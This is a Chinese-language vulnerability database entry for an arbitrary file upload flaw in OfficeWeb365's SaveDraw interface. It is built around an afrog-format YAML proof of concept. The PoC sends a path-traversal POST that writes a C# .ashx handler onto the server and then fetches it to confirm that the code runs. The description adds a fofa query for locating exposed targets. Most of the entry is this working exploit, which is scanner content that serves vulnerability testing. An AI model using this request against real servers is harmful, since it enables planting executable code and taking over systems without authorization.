---
title: 'officeweb365-savedraw-fileupload: OfficeWeb365 SaveDraw 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OfficeWeb365 SaveDraw
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/officeweb365-savedraw-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/vSbQO8yu2KCRspK0I3VDgNT_gBbC7B_bdtydekGjaBuPRQRIm5y0YGz5udZLinH0AuHYdj5IHFmHw-UQl2YMXN58hnIkXisW1nmKvIQZtnV1lWvcRbQQTVzA2mgHRR-pjYE
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/OfficeWeb365-SaveDraw-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://openeuler.csdn.net/69eee94d54b52172bc703c8a.html
- https://stack.chaitin.com/vuldb/detail/1471719b-a3b5-4008-901a-02e9110b5c92
- https://cn-sec.com/archives/2105313.html
- https://github.com/yujiangxian/pocwiki/blob/main/OfficeWeb365/OfficeWeb365SaveDraw%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.yingjikeji.cn/sys-nd/216.html
- https://cn-sec.com/archives/3458220.html
- https://www.ddpoc.com/DVB-2023-4567.html
- https://nvd.nist.gov/vuln/detail/CVE-2024-48694
- https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/32024c5dbb7ff60fa7347cccf6ebb3763a513e7a/docs/wiki/webapp/OfficeWeb365/OfficeWeb365%20SaveDraw%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# officeweb365-savedraw-fileupload: OfficeWeb365 SaveDraw 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vSbQO8yu2KCRspK0I3VDgNT_gBbC7B_bdtydekGjaBuPRQRIm5y0YGz5udZLinH0AuHYdj5IHFmHw-UQl2YMXN58hnIkXisW1nmKvIQZtnV1lWvcRbQQTVzA2mgHRR-pjYE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OfficeWeb365 SaveDraw
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OfficeWeb365 SaveDraw 接口存在任意文件上传漏洞，攻击者通过漏洞可以在服务器中上传任意文件获取服务器权限fofa: "OfficeWeb365"

## PoC

```yaml
id: officeweb365-savedraw-fileupload

info:
  name: OfficeWeb365 SaveDraw 任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    OfficeWeb365 SaveDraw 接口存在任意文件上传漏洞，攻击者通过漏洞可以在服务器中上传任意文件获取服务器权限
    fofa: "OfficeWeb365"
  tags: officeweb365,fileupload
  created: 2023/09/05

set:
  r1: randomInt(1, 20)
  r2: randomInt(40000, 44800)
  r3: randomInt(40000, 44800)
rules:
  r0:
    request:
      method: POST
      path: /PW/SaveDraw?path=../../Content/img&idx={{r1}}.ashx
      body: |
        data:image/png;base64,{{filehash}}<%@ Language="C#" Class="Handler1" %>public class Handler1:System.Web.IHttpHandler
        {
        public void ProcessRequest(System.Web.HttpContext context)
        {
        System.Web.HttpResponse response = context.Response;
        response.Write({{r2}} * {{r3}});

        string filePath = context.Server.MapPath("/") + context.Request.Path;
        if (System.IO.File.Exists(filePath))
        {
            System.IO.File.Delete(filePath);
        }
        }
        public bool IsReusable
        {
        get { return false; }
        }
        }///---
    expression: response.status == 200 && response.body == b"ok"
  r1:
    request:
      method: GET
      path: /Content/img/UserDraw/drawPW{{r1}}.ashx
    expression: response.status == 200 && response.body.bcontains(bytes(string(r2 * r3)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_officeweb365-savedraw-fileupload-officeweb365-savedraw-任意文件上传漏洞.yaml`](../../pocs/2025/2025_officeweb365-savedraw-fileupload-officeweb365-savedraw-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/officeweb365-savedraw-fileupload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/OfficeWeb365-SaveDraw-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://openeuler.csdn.net/69eee94d54b52172bc703c8a.html
- https://stack.chaitin.com/vuldb/detail/1471719b-a3b5-4008-901a-02e9110b5c92
- https://cn-sec.com/archives/2105313.html
- https://github.com/yujiangxian/pocwiki/blob/main/OfficeWeb365/OfficeWeb365SaveDraw%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.yingjikeji.cn/sys-nd/216.html
- https://cn-sec.com/archives/3458220.html
- https://www.ddpoc.com/DVB-2023-4567.html
- https://nvd.nist.gov/vuln/detail/CVE-2024-48694
- https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/32024c5dbb7ff60fa7347cccf6ebb3763a513e7a/docs/wiki/webapp/OfficeWeb365/OfficeWeb365%20SaveDraw%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
